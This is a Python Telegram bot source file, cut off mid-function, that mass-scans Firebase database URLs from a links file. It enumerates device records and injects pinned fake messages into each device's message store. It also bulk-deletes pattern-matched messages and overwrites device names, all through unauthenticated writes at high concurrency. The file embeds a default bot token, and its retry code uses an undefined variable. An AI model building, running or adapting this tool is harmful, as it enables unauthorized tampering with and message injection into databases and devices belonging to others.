"""
Mass Firebase Sender Bot - Production Edition with Links Manager & Match/Delete
================================================================================
• Features:
  1. Broadcast Injection: Scans devices across databases, then broadcasts message.
  2. Match & Delete Cleaner: Scans /messages on target databases, matches pattern (e.g. url/text),
     and deletes matching messages across all devices with 1-click confirmation!
  3. Manage links.txt (New):
     - View link count & download/export links.txt directly to chat.
     - Add new link(s) directly from chat.
     - Remove specific link(s) directly from chat.
     - Upload a whole new links.txt file to replace or append!
• Native Telegram Button Styles (style="primary", style="success", style="danger")
• Instant Pipeline Launch: Immediate feedback and direct asynchronous launch.
• Railway Free Plan Safe: aiohttp coroutines, minimal RAM footprint, auto-clearing memory.
"""

import asyncio
import aiohttp
import telebot
from telebot import types
import threading
import time
import os
import gc
import json
import urllib.request
import urllib.error
import io
import tempfile
import zlib
import re
import html
import socket
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timezone, timedelta

IST_TZ = timezone(timedelta(hours=5, minutes=30))

# Prefer IPv4 on VPS without IPv6 routing (prevents [Errno 101] Network is unreachable on api.telegram.org)
_orig_getaddrinfo = socket.getaddrinfo
def _ipv4_preferred_getaddrinfo(host, port, family=0, type=0, proto=0, flags=0):
    if family == 0:
        try:
            res = _orig_getaddrinfo(host, port, socket.AF_INET, type, proto, flags)
            if res:
                return res
        except Exception:
            pass
    return _orig_getaddrinfo(host, port, family, type, proto, flags)
socket.getaddrinfo = _ipv4_preferred_getaddrinfo

# Raise open-file-descriptor limit on Linux containers so high concurrency never drops sockets
try:
    import resource
    _soft, _hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    if _soft < _hard:
        resource.setrlimit(resource.RLIMIT_NOFILE, (min(_hard, 65535), _hard))
    _FD_LIMIT = resource.getrlimit(resource.RLIMIT_NOFILE)[0]
except Exception:
    _FD_LIMIT = 4096

def _safe_limit(desired: int) -> int:
    return max(100, min(desired, _FD_LIMIT - 128))

def _cluster_limit(desired: int, clusters: int = 4) -> int:
    return max(60, min(desired, (_FD_LIMIT - 128) // max(1, clusters)))

def _new_fast_loop(dns_workers: int = 64):
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    dns_pool = ThreadPoolExecutor(max_workers=dns_workers)
    loop.set_default_executor(dns_pool)
    return loop, dns_pool

# ── Config (4 CPU / 8GB RAM Tuned) ──────────────────────────────────────────
CPU_CORES           = max(1, min(4, os.cpu_count() or 4))
BOT_TOKEN           = os.environ.get("BOT_TOKEN", "9107978787:AAF6hvEcZq-7XvOW98L5MqpE3ldr13c8dR8")
LINKS_FILE          = os.environ.get("LINKS_FILE", "links.txt")
MAX_CONCURRENT_JOBS = int(os.environ.get("MAX_CONCURRENT_JOBS", "2"))
FETCH_CONCURRENCY   = int(os.environ.get("FETCH_CONCURRENCY", "240"))
SEND_CONCURRENCY    = int(os.environ.get("SEND_CONCURRENCY", "240"))
SEND_CHUNK          = int(os.environ.get("SEND_CHUNK", "250"))
PROGRESS_INTERVAL   = 5.0  # Safe rate limit: ~12 edits/min per chat (never triggers Telegram 429)

_DATE_STR = "30-12-2099 | 11:59:59 pm"
_MSG_ID   = "zzzzzzzz_panelxlucky"
_MSG_NUM  = 9999999999999
TG_API    = f"https://api.telegram.org/bot{BOT_TOKEN}"

bot = telebot.TeleBot(BOT_TOKEN, threaded=True, num_threads=2)

# ── User Registry & State Machine ───────────────────────────────────────────
_jobs: dict = {}
_jobs_lock = threading.Lock()

def _get(cid):
    with _jobs_lock:
        return _jobs.get(cid)

def _set(cid, state):
    with _jobs_lock:
        _jobs[cid] = state

def _del(cid):
    with _jobs_lock:
        _jobs.pop(cid, None)

def _active_count():
    with _jobs_lock:
        return sum(1 for j in _jobs.values() if j.get("active"))

def _new_state(**kw):
    return {
        "step": "IDLE",
        "action": "broadcast",  # "broadcast", "delete", "manage_links"
        "active": False,
        "stop": False,
        "success": 0,
        "failed": 0,
        "total": 0,
        "urls": [],
        "targets": [],
        "message": "",
        "sender": "",
        "match_pattern": "",
        "prompt_mid": None,
        **kw
    }

# ── Helper functions for links.txt disk operations ──────────────────────────
def extract_urls_from_text(raw_text: str) -> list:
    """Extracts all valid HTTP/HTTPS URLs from any text string or formatted block."""
    urls = []
    seen = set()
    found = re.findall(r'https?://[^\s,\'"\]\[\)\(<>]+', raw_text)
    for u in found:
        clean = u.strip().rstrip("/")
        if clean not in seen:
            seen.add(clean)
            urls.append(clean)
    return urls

def read_server_links():
    if not os.path.exists(LINKS_FILE):
        return []
    try:
        with open(LINKS_FILE, "r", encoding="utf-8") as f:
            return [l.strip().rstrip("/") for l in f if l.strip().startswith("http")]
    except Exception:
        return []

def write_server_links(links_list):
    # deduplicate while preserving order
    seen = set()
    deduped = []
    for l in links_list:
        clean = l.strip().rstrip("/")
        if clean.startswith("http") and clean not in seen:
            seen.add(clean)
            deduped.append(clean)
    with open(LINKS_FILE, "w", encoding="utf-8") as f:
        f.write("\n".join(deduped) + "\n")
    return len(deduped)

# ── Button & Keyboard Helpers ──────────────────────────────────────────────
def styled_button(text, callback_data=None, url=None, style=None):
    btn = {"text": text}
    if callback_data:
        btn["callback_data"] = callback_data
    if url:
        btn["url"] = url
    if style:
        btn["style"] = style
    m = _PREMIUM_EMOJI_RE.match(text.strip())
    if m:
        eid = _PREMIUM_EMOJI_MAP.get(m.group(0))
        if eid:
            btn["icon_custom_emoji_id"] = eid
    return btn

def main_menu_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📁 Server Links", callback_data="mode_default", style="primary"),
                styled_button("✏️ Custom Links", callback_data="mode_custom", style="primary")
            ],
            [
                styled_button("🗑️ Match & Delete", callback_data="mode_delete_menu", style="danger"),
                styled_button("🏷️ Device Change", callback_data="mode_rename", style="primary")
            ],
            [
                styled_button("⚙️ Manage links.txt", callback_data="manage_links_menu", style="primary"),
                styled_button("⏰ Scheduler", callback_data="sched_menu", style="success")
            ],
            [
                styled_button("📊 System & Status", callback_data="server_status", style="primary"),
                styled_button("ℹ️ User Guide", callback_data="help", style="primary")
            ],
            [
                styled_button("🔙 Close", callback_data="cancel", style="danger")
            ]
        ]
    }

def manage_links_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("➕ Add Links", callback_data="links_add", style="success"),
                styled_button("➖ Remove Links", callback_data="links_remove", style="danger")
            ],
            [
                styled_button("📥 Export / Download links.txt", callback_data="links_export", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="primary")
            ]
        ]
    }

def delete_source_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📁 From links.txt", callback_data="del_from_server", style="primary"),
                styled_button("✏️ Custom URLs", callback_data="del_from_custom", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="danger")
            ]
        ]
    }

def rename_source_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📁 From links.txt", callback_data="rename_from_server", style="primary"),
                styled_button("✏️ Custom URLs", callback_data="rename_from_custom", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="danger")
            ]
        ]
    }

def custom_links_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("✅ Done & Scan Devices", callback_data="custom_done", style="success"),
                styled_button("🔙 Cancel", callback_data="cancel", style="danger")
            ]
        ]
    }

def confirm_broadcast_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📢 Launch Broadcast", callback_data="start_job", style="success")
            ],
            [
                styled_button("🔙 Cancel", callback_data="cancel", style="danger")
            ]
        ]
    }

def confirm_delete_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("🗑️ Yes, Delete All Matched", callback_data="start_delete_job", style="danger")
            ],
            [
                styled_button("🔙 Cancel", callback_data="cancel", style="primary")
            ]
        ]
    }

def stop_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("🛑 ABORT / STOP", callback_data="stop_job", style="danger")
            ]
        ]
    }

def back_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("🔙 Back", callback_data="cancel", style="danger")
            ]
        ]
    }

# ── Raw HTTP Telegram Message Helpers ───────────────────────────────────────
_PREMIUM_EMOJI_MAP = {
    "🔥": "5990239596955308193",
    "⬆️": "5213346941584286977",
    "⬆": "5213346941584286977",
    "🆕": "5352801244035444565",
    "🎉": "5300831396724516426",
    "🚀": "5301217900831481123",
    "🌸": "5422631931890137850",
    "✔️": "6080263490163973583",
    "✔": "6080263490163973583",
    "✅": "6246537187614005254",
    "♥️": "5893406892092297627",
    "❤️": "5893406892092297627",
    "💘": "5832411746534429224",
    "👋": "6041921818896372382",
    "🎭": "6032625495328165724",
    "👇": "6158961528843279205",
    "🔗": "5990023031819341856",
    "👤": "5884366771913233289",
    "🇬🇧": "5293993521026453119",
    "🇮🇳": "6129782715035163979",
    "🏡": "5938537205847822613",
    "❌": "5465334648525574077",
    "📖": "5258328383183396223",
    "📥": "6134303073624923261",
    "💬": "5445140257760639304",
    "🕒": "5778605968208170641",
    "⏰": "5778605968208170641",
    "✏️": "5300965502783365458",
    "✏": "5300965502783365458",
    "📷": "6030506650522096180",
    "⚠️": "5832617548482351233",
    "⚠": "5832617548482351233",
    "📅": "5891100675042974129",
    "💸": "5409078930659357770",
    "😀": "5832530897517154496",
    "🧾": "6334448145891592172",
    "🤑": "5474245013447679322",
    "📦": "5778672437122045013",
    "😴": "5353038274690573449",
    "🥇": "6320970383897926576",
    "🥈": "6192572461138057389",
    "🥉": "6192885190591780669",
    "📍": "5447187153274567373",
    "🔑": "5301242953375717524",
    "✍️": "5314628468061810034",
    "✍": "5314628468061810034",
    "♻️": "5803057229909202251",
    "♻": "5803057229909202251",
    "👁": "6037397706505195857",
    "🗑️": "5992276017044001388",
    "🗑": "5992276017044001388",
    "⭐️": "5438496463044752972",
    "⭐": "5438496463044752972",
    "🔍": "5444989577422993015",
    "⚡": "6087079590377820415",
    "👑": "6089003761496232797",
    "📊": "6093382540784046658",
    "📢": "6095891759462617671",
    "🌐": "6010388748829726066",
    "📱": "6087128656084210204",
    "⚙️": "6010355840790303830",
    "⚙": "6010355840790303830",
    "🛡️": "6086672466132865380",
    "🛡": "6086672466132865380",
    "🛑": "6010328889870522108",
    "🏷️": "5904544038643569182",
    "🏷": "5904544038643569182",
    "✨": "6010338729640596556",
    "📁": "5801041301109478774",
    "📜": "5926764846518376076",
    "🔁": "6008230201345971113",
    "🏁": "5460948786836687726",
    "🎯": "5228855127892327218",
    "🤖": "5431490770089560625",
}
_PREMIUM_EMOJI_RE = re.compile(
    "|".join(re.escape(k) for k in sorted(_PREMIUM_EMOJI_MAP.keys(), key=len, reverse=True))
)

def apply_premium_emojis(html_text: str) -> str:
    """Wraps matching emojis in <tg-emoji> tags for Telegram Premium-owned bots."""
    if not html_text or "<tg-emoji" in html_text:
        return html_text
    return _PREMIUM_EMOJI_RE.sub(
        lambda m: f'<tg-emoji emoji-id="{_PREMIUM_EMOJI_MAP[m.group(0)]}">{m.group(0)}</tg-emoji>',
        html_text
    )

def safe_answer_cb(call_id: str, text: str = None, show_alert: bool = False):
    """Safely answers a callback query without crashing if the query expired."""
    try:
        bot.answer_callback_query(call_id, text=text, show_alert=show_alert)
    except Exception:
        pass

# ── Global + Per-Chat Telegram Rate Limiter ──────────────────────────────────
_tg_rate_lock = threading.Lock()
_tg_last_chat_call = {}
_tg_global_cooldown_until = 0.0
_TG_MIN_CHAT_GAP = 1.25  # Minimum seconds between consecutive API calls to same chat

def _tg_wait_slot(cid: int):
    """Enforces safe pacing per-chat and respects global 429 cooldowns."""
    while True:
        with _tg_rate_lock:
            now = time.time()
            wait_global = _tg_global_cooldown_until - now
            wait_chat = (_tg_last_chat_call.get(cid, 0.0) + _TG_MIN_CHAT_GAP) - now
            wait_sec = max(wait_global, wait_chat)
            if wait_sec <= 0:
                _tg_last_chat_call[cid] = now
                return
        time.sleep(min(wait_sec, 5.0))

def _tg_set_cooldown(retry_after: float):
    global _tg_global_cooldown_until
    with _tg_rate_lock:
        until = time.time() + min(float(retry_after) + 1.0, 60.0)
        if until > _tg_global_cooldown_until:
            _tg_global_cooldown_until = until

def send_telegram_message(cid: int, text: str, reply_markup: dict = None) -> int:
    payload = {
        "chat_id": cid,
        "text": apply_premium_emojis(text),
        "parse_mode": "HTML"
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    data_bytes = json.dumps(payload).encode()
    for attempt in range(3):
        _tg_wait_slot(cid)
        try:
            req = urllib.request.Request(
                f"{TG_API}/sendMessage",
                data=data_bytes,
                headers={"Content-Type": "application/json"}
            )
            with urllib.request.urlopen(req, timeout=10) as r:
                res = json.loads(r.read().decode())
                if res.get("ok"):
                    return res["result"]["message_id"]
        except urllib.error.HTTPError as e:
            raw_err = e.read().decode()
            if e.code == 429:
                try:
                    retry_after = json.loads(raw_err).get("parameters", {}).get("retry_after", 3)
                except Exception:
                    retry_after = 3
                _tg_set_cooldown(retry_after)
                continue
            print(f"[send_err:{cid}] {e.code}: {raw_err}")
            break
        except Exception as e:
            if attempt < 2:
                time.sleep(0.8)
                continue
            print(f"[send_err:{cid}] {e}")
            break
    return None

def edit_telegram_message(cid: int, mid: int, text: str, reply_markup: dict = None, skip_on_cooldown: bool = False) -> bool:
    if skip_on_cooldown:
        with _tg_rate_lock:
            if time.time() < _tg_global_cooldown_until:
                return False
    payload = {
        "chat_id": cid,
        "message_id": mid,
        "text": apply_premium_emojis(text),
        "parse_mode": "HTML"
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    data_bytes = json.dumps(payload).encode()
    for attempt in range(3):
        if skip_on_cooldown:
            with _tg_rate_lock:
                if time.time() < _tg_global_cooldown_until:
                    return False
        _tg_wait_slot(cid)
        try:
            req = urllib.request.Request(
                f"{TG_API}/editMessageText",
                data=data_bytes,
                headers={"Content-Type": "application/json"}
            )
            with urllib.request.urlopen(req, timeout=10) as r:
                res = json.loads(r.read().decode())
                return res.get("ok", False)
        except urllib.error.HTTPError as e:
            raw_err = e.read().decode()
            desc = raw_err.lower()
            if "message is not modified" in desc:
                return True
            if e.code == 429:
                try:
                    retry_after = json.loads(raw_err).get("parameters", {}).get("retry_after", 3)
                except Exception:
                    retry_after = 3
                _tg_set_cooldown(retry_after)
                continue
            print(f"[edit_err:{cid}] {e.code}: {desc}")
            break
        except Exception as e:
            if attempt < 2:
                time.sleep(0.8)
                continue
            print(f"[edit_err:{cid}] {e}")
            break
    return False

# ── Async Core Helpers (Broadcast & Delete) ─────────────────────────────────
async def _fetch_clients(session: aiohttp.ClientSession, sem: asyncio.Semaphore, base_url: str):
    """
    Comprehensive Multi-Node Device Discovery.
    Checks /clients, /messages, and secondary device nodes with fast shallow queries,
    guaranteeing zero missed devices across different Firebase panel structures.
    """
    async with sem:
        dev_set = set()
        has_responded = False

        # 1. Primary nodes: check /clients first (halves request load), then /messages if empty
        async def _check_shallow(node: str, retries: int = 2):
            for _att in range(retries):
                try:
                    async with session.get(
                        f"{base_url}/{node}.json?shallow=true",
                        timeout=aiohttp.ClientTimeout(total=12.0, sock_connect=6.0, sock_read=8.0)
                    ) as r:
                        if r.status == 200:
                            data = await r.json(content_type=None)
                            if isinstance(data, dict):
                                return True, set(data.keys())
                            return True, set()
                        await r.read()
                        if r.status == 429 and _att + 1 < retries:
                            await asyncio.sleep(0.3)
                            continue
                        return (r.status not in (401, 403, 404)), set()
                except Exception:
                    if retries > 1 and _att == 0:
                        await asyncio.sleep(0.15)
                        continue
                    return False, set()
            return False, set()

        ok_c, devs_c = await _check_shallow("clients", 2)
        if ok_c:
            has_responded = True
            dev_set.update(devs_c)

        if not dev_set:
            ok_m, devs_m = await _check_shallow("messages", 2)
            if ok_m:
                has_responded = True
                dev_set.update(devs_m)

        # 2. Fallback check ONLY if DB is actually alive (has_responded=True) and primary nodes were empty
        if not dev_set and has_responded:
            fallback_nodes = ["devices", "users", "user_data", "user_sms", "All_User"]
            fallback_results = await asyncio.gather(
                *(_check_shallow(fn, 1) for fn in fallback_nodes)
            )
            for ok_f, devs_f in fallback_results:
                if ok_f:
                    has_responded = True
                dev_set.update(devs_f)

        if not has_responded:
            return base_url, None  # Connection error / offline link
        return base_url, list(dev_set)

async def _push_message(session: aiohttp.ClientSession, sem: asyncio.Semaphore,
                        base_url: str, dev_id: str, msg: str, sender: str) -> bool:
    payload = {
        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": msg,
        "sender": sender,
        "type": "incoming"
    }
    url = f"{base_url}/messages/{dev_id}/{_MSG_ID}.json"
    async with sem:
        for attempt in range(2):
            try:
                async with session.put(
                    url, json=payload,
                    timeout=aiohttp.ClientTimeout(total=6.0, sock_connect=2.5, sock_read=3.5),
                ) as r:
                    status = r.status
                    await r.read()  # Crucial: releases connection back to pool / closes socket
                    if status == 200:
                        return True
                    if status == 429 and attempt == 0:
                        await asyncio.sleep(0.35)
                        continue
                    return False
            except Exception:
                return False
    return False

# ── Two-Phase Device-by-Device Match & Scan Engine ───────────────────────────
async def _fetch_messages_and_match(session: aiohttp.ClientSession, sem: asyncio.Semaphore, base_url: str, pattern: str, state: dict = None):
    """
    Two-Phase Zero-Truncation Device Engine (Railway 500MB Safe).
    Matches text across any field (message, body, etc.) and grabs the PARENT key.
    """
    if state and state.get("stop"):
        return base_url, []

    matches = []
    pat_lower = pattern.lower().strip()
    pat_bytes = pat_lower.encode("utf-8")

    async with sem:
        if state and state.get("stop"):
            return base_url, []

        # Fast-Path: Single GET /messages.json for the entire DB (capped at 6MB to prevent OOM spikes)
        try:
            async with session.get(
                f"{base_url}/messages.json",
                timeout=aiohttp.ClientTimeout(total=20, sock_connect=5, sock_read=14)
            ) as r:
                if r.status == 200:
                    raw = await r.content.read(16_777_217)
                    if len(raw) > 16_777_216:
                        del raw
                    else:
                        if not raw or raw == b"null":
                            return base_url, []
                        if pat_bytes not in raw.lower():
                            del raw
                            return base_url, []
                        data = json.loads(raw)
                        del raw
                        if isinstance(data, dict):
                            for dev_id, dev_msgs in data.items():
                                if not isinstance(dev_msgs, dict):
                                    continue
                                for msg_key, msg_obj in dev_msgs.items():
                                    if not isinstance(msg_obj, dict):
                                        continue
                                    for field_val in msg_obj.values():
                                        if isinstance(field_val, str) and pat_lower in field_val.lower():
                                            matches.append((base_url, str(dev_id), str(msg_key)))
                                            break
                            del data
                            return base_url, list(set(matches))
                elif r.status in (401, 403, 404):
                    await r.read()
                    return base_url, []
                else:
                    await r.read()
        except Exception:
            pass

        # Fallback: Phase 1 Shallow query if /messages.json was too large or timed out
        try:
            async with session.get(
                f"{base_url}/messages.json?shallow=true",
                timeout=aiohttp.ClientTimeout(total=10, connect=2.5, sock_read=6)
            ) as r:
                if r.status != 200:
                    await r.read()
                    return base_url, []
                devs_dict = await r.json(content_type=None)
                if not isinstance(devs_dict, dict):
                    return base_url, []
                devs = list(devs_dict.keys())
                del devs_dict
        except Exception:
            return base_url, []

        if not devs:
            return base_url, []

        # Phase 2: Chunked concurrent micro-queries per device (never spawn thousands at once)
        dev_sem = asyncio.Semaphore(80)

        async def check_device(dev_id):
            if state and state.get("stop"):
                return []
            async with dev_sem:
                try:
                    async with session.get(
                        f"{base_url}/messages/{dev_id}.json",
                        timeout=aiohttp.ClientTimeout(total=20, sock_connect=5, sock_read=12)
                    ) as mr:
                        if mr.status != 200:
                            await mr.read()
                            return []
                        raw = await mr.read()
                        # Fast byte pre-check: skip json.loads() if pattern is absent
                        if not raw or pat_bytes not in raw.lower():
                            del raw
                            return []
                        data = json.loads(raw)
                        del raw
                        if not isinstance(data, dict):
                            return []

                        dev_hits = []
                        # Iterate through messages (msg_key is the parent ID like 99999999999)
                        for msg_key, msg_obj in data.items():
                            if not isinstance(msg_obj, dict):
                                continue

                            # Check all fields inside this message object
                            for field_val in msg_obj.values():
                                if isinstance(field_val, str) and pat_lower in field_val.lower():
                                    dev_hits.append((base_url, str(dev_id), str(msg_key)))
                                    break

                        del data
                        return list(set(dev_hits))
                except Exception:
                    return []

        CHUNK = 250
        for i in range(0, len(devs), CHUNK):
            if state and state.get("stop"):
                break
            chunk = devs[i:i + CHUNK]
            results = await asyncio.gather(*(check_device(d) for d in chunk), return_exceptions=True)
            for res in results:
                if isinstance(res, list) and res:
                    matches.extend(res)

        del devs
        return base_url, matches
      
async def _delete_single_message(session: aiohttp.ClientSession, sem: asyncio.Semaphore,
                                 base_url: str, dev_id: str, msg_key: str) -> bool:
    url = f"{base_url}/messages/{dev_id}/{msg_key}.json"
    async with sem:
        for attempt in range(2):
            try:
                async with session.delete(
                    url,
                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10),
                ) as r:
                    status = r.status
                    await r.read()  # Crucial: releases connection back to pool / closes socket
                    if status in (200, 204):
                        return True
                    if status == 429:
                        await asyncio.sleep(0.5 + 0.2 * attempt)
                        continue
                    return False
            except Exception:
                if attempt == 0:
                    await asyncio.sleep(0.2)
                    continue
                return False
    return False

# ── Unified 4-Core / 8GB RAM Engines (Step-by-Step, Zero Telegram 429) ────────
def _start_progress_poller(cid: int, mid: int, render_fn, stop_fn=None) -> threading.Event:
    """Single background poller that edits Telegram at most once every PROGRESS_INTERVAL seconds."""
    stop_evt = threading.Event()
    def _poll():
        first = True
        while not stop_evt.is_set():
            stop_evt.wait(0.8 if first else PROGRESS_INTERVAL)
            first = False
            if stop_evt.is_set() or (stop_fn and stop_fn()):
                break
            try:
                txt = render_fn()
                if txt:
                    edit_telegram_message(cid, mid, txt, reply_markup=stop_keyboard())
            except Exception:
                pass
    threading.Thread(target=_poll, daemon=True).start()
    return stop_evt

def _run_in_clusters(items: list, num_clusters: int, cluster_coro_fn):
    """Distributes work across up to CPU_CORES parallel event loops (utilizes all 4 CPU cores)."""
    if not items:
        return
    n = max(1, min(2, num_clusters, len(items)))
    slices = [items[i::n] for i in range(n) if items[i::n]]

    def _cluster_thread(sub_items: list):
        loop, dns_pool = _new_fast_loop(32)
        try:
            loop.run_until_complete(cluster_coro_fn(sub_items))
        finally:
            loop.close()
            dns_pool.shutdown(wait=False)

    if len(slices) == 1:
        _cluster_thread(slices[0])
        return

    threads = [threading.Thread(target=_cluster_thread, args=(s,), daemon=True) for s in slices]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

def _engine_fetch_devices(urls: list, stop_fn=None, progress_cb=None) -> tuple:
    """
    Step 1: Fetch all devices in 1 go across all URLs using 4-core parallel clusters.
    Uses aiohttp's native DNS cache (no custom DNS semaphore bottleneck).
    Returns (db_map, active_urls, empty_count, error_count).
    """
    db_map = {}
    active_urls = []
    retry_urls = []
    lock = threading.Lock()
    total = len(urls)
    done = empty = errors = devs_found = 0
    num_clusters = min(2, max(1, total))
    workers_per_cluster = max(80, FETCH_CONCURRENCY // num_clusters)

    async def _cluster(sub_urls: list, is_retry: bool = False):
        nonlocal done, empty, errors, devs_found
        queue = asyncio.Queue()
        for u in sub_urls:
            queue.put_nowait(u)

        connector = aiohttp.TCPConnector(
            limit=_cluster_limit(workers_per_cluster * 2 + 50, num_clusters),
            use_dns_cache=True,
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=3600,
            keepalive_timeout=30
        )
        async with aiohttp.ClientSession(connector=connector) as session:
            sem = asyncio.Semaphore(workers_per_cluster)

            async def _worker():
                nonlocal done, empty, errors, devs_found
                while True:
                    if stop_fn and stop_fn():
                        return
                    try:
                        u = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return
                    try:
                        bu, devs = await _fetch_clients(session, sem, u)
                    except Exception:
                        bu, devs = u, None
                    finally:
                        queue.task_done()

                    with lock:
                        if not is_retry:
                            done += 1
                            if devs is None:
                                errors += 1
                                retry_urls.append(bu)
                            elif not devs:
                                empty += 1
                            else:
                                active_urls.append(bu)
                                db_map[bu] = devs
                                devs_found += len(devs)
                        else:
                            if devs:
                                errors = max(0, errors - 1)
                                active_urls.append(bu)
                                db_map[bu] = devs
                                devs_found += len(devs)
                            elif devs is not None:
                                errors = max(0, errors - 1)
                                empty += 1
                        if progress_cb:
                            progress_cb(done, total, devs_found, empty, errors, None)

            workers = [asyncio.create_task(_worker()) for _ in range(min(workers_per_cluster, len(sub_urls) or 1))]
            await asyncio.gather(*workers, return_exceptions=True)

    _run_in_clusters(urls, num_clusters, lambda sub: _cluster(sub, False))
    if retry_urls and not (stop_fn and stop_fn()):
        _run_in_clusters(retry_urls, min(CPU_CORES, len(retry_urls)), lambda sub: _cluster(sub, True))
    gc.collect()
    return db_map, active_urls, empty, errors

def _build_rename_payload(new_name: str) -> dict:
    return {
        "deviceName": new_name, "model": new_name, "modelName": new_name,
        "name": new_name, "device": new_name, "deviceModel": new_name,
        "device_name": new_name, "model_name": new_name, "phoneName": new_name,
        "displayName": new_name, "customName": new_name, "label": new_name,
        "nickname": new_name, "brand": new_name, "manufacturer": new_name,
        "android": new_name, "androidVer": new_name, "androidVersion": new_name,
        "androidName": new_name,
    }

def _engine_rename_devices(db_map: dict, new_name: str, stop_fn=None, progress_cb=None) -> tuple:
    """
    Step 2: Change device name across all fetched devices using 4-core parallel clusters.
    Returns (ok_count, failed_count, total_devs).
    """
    patch_payload = _build_rename_payload(new_name)
    db_items = list(db_map.items())
    total_dbs = len(db_items)
    total_devs = sum(len(v) for _, v in db_items)
    if not db_items:
        return 0, 0, 0

    ok_count = 0
    dbs_done = 0
    retry_targets = []
    lock = threading.Lock()
    num_clusters = min(CPU_CORES, max(1, total_dbs))
    CHUNK = 200

    async def _cluster(sub_items: list):
        nonlocal ok_count, dbs_done
        queue = asyncio.Queue()
        for item in sub_items:
            queue.put_nowait(item)

        connector = aiohttp.TCPConnector(
            limit=_cluster_limit(180, num_clusters),
            use_dns_cache=True,
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=3600,
            keepalive_timeout=30
        )
        dev_sem = asyncio.Semaphore(120)

        async with aiohttp.ClientSession(connector=connector) as session:
            async def _worker():
                nonlocal ok_count, dbs_done
                while True:
                    if stop_fn and stop_fn():
                        return
                    try:
                        bu, dev_ids = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return

                    db_ok = 0
                    db_fail = []
                    try:
                        for i in range(0, len(dev_ids), CHUNK):
                            if stop_fn and stop_fn():
                                break
                            chunk = dev_ids[i:i + CHUNK]
                            multipath = {
                                f"{node}/{d}/{fk}": new_name
                                for d in chunk
                                for node in ("clients", "devices", "users")
                                for fk in patch_payload
                            }
                            chunk_ok = False
                            for attempt in range(2):
                                try:
                                    async with session.patch(
                                        f"{bu}/.json?print=silent",
                                        json=multipath,
                                        timeout=aiohttp.ClientTimeout(total=18, sock_connect=4, sock_read=12),
                                    ) as r:
                                        st = r.status
                                        await r.read()
                                        if st in (200, 204):
                                            db_ok += len(chunk)
                                            chunk_ok = True
                                            break
                                        if st == 429:
                                            await asyncio.sleep(0.35 + 0.3 * attempt)
                                            continue
                                        break
                                except Exception:
                                    if attempt == 0:
                                        await asyncio.sleep(0.2)
                                        continue
                                    break
                            del multipath

                            if not chunk_ok and not (stop_fn and stop_fn()):
                                node_patch = {f"{d}/{fk}": new_name for d in chunk for fk in patch_payload}
                                async def _patch_node(np):
                                    try:
                                        async with session.patch(
                                            f"{bu}/{np}.json?print=silent",
                                            json=node_patch,
                                            timeout=aiohttp.ClientTimeout(total=12, sock_connect=3.5, sock_read=8)
                                        ) as nr:
                                            st = nr.status
                                            await nr.read()
                                            return st in (200, 204)
                                    except Exception:
                                        return False
                                c_ok, d_ok, u_ok = await asyncio.gather(
                                    _patch_node("clients"), _patch_node("devices"), _patch_node("users")
                                )
                                del node_patch
                                if c_ok or d_ok or u_ok:
                                    db_ok += len(chunk)
                                else:
                                    fb_res = await asyncio.gather(
                                        *(_rename_single_device(session, dev_sem, bu, d, patch_payload) for d in chunk),
                                        return_exceptions=True
                                    )
                                    for res in fb_res:
                                        if isinstance(res, tuple):
                                            _, did, ok = res
                                            if ok:
                                                db_ok += 1
                                            else:
                                                db_fail.append((bu, did))
                    except Exception:
                        pass
                    finally:
                        queue.task_done()

                    with lock:
                        dbs_done += 1
                        ok_count += db_ok
                        if db_fail:
                            retry_targets.extend(db_fail)
                        if progress_cb:
                            progress_cb(dbs_done, total_dbs, ok_count, len(retry_targets), total_devs)

            workers = [asyncio.create_task(_worker()) for _ in range(min(60, len(sub_items) or 1))]
            await asyncio.gather(*workers, return_exceptions=True)

    _run_in_clusters(db_items, num_clusters, _cluster)

    # Final retry pass for any failed targets
    failed_count = 0
    if retry_targets and not (stop_fn and stop_fn()):
        r_clusters = min(CPU_CORES, max(1, len(retry_targets)))
        rem_retry = len(retry_targets)
        async def _retry_cluster(sub_targets: list):
            nonlocal ok_count, failed_count, rem_retry
            connector = aiohttp.TCPConnector(
                limit=80, use_dns_cache=True,
                enable_cleanup_closed=True, family=socket.AF_INET,
                ttl_dns_cache=3600, keepalive_timeout=15
            )
            r_sem = asyncio.Semaphore(60)
            async with aiohttp.ClientSession(connector=connector) as session:
                for i in range(0, len(sub_targets), 200):
                    if stop_fn and stop_fn():
                        break
                    batch = sub_targets[i:i + 200]
                    res = await asyncio.gather(
                        *(_rename_single_device(session, r_sem, bu, did, patch_payload) for bu, did in batch),
                        return_exceptions=True
                    )
                    ok_b = sum(1 for x in res if isinstance(x, tuple) and x[2])
                    fail_b = len(batch) - ok_b
                    with lock:
                        ok_count += ok_b
                        failed_count += fail_b
                        rem_retry = max(0, rem_retry - len(batch))
                        if progress_cb:
                            progress_cb(total_urls, total_urls, ok_count, rem_retry, total_devs)

        _run_in_clusters(retry_targets, r_clusters, _retry_cluster)
    else:
        failed_count = len(retry_targets)

